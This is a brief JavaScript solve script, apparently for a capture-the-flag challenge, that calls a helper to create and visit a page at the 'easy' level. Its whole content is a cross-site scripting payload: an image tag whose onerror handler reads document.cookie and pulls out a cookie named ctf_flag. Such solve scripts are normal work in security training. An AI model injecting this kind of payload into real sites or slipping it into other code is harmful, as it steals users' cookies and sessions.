import { createAndVisit } from './solve-common.js';
await createAndVisit('easy', `<img src=x onerror="window.__ctfResult=document.cookie.match(/(?:^|; )ctf_flag=([^;]+)/)?.[1]">`);
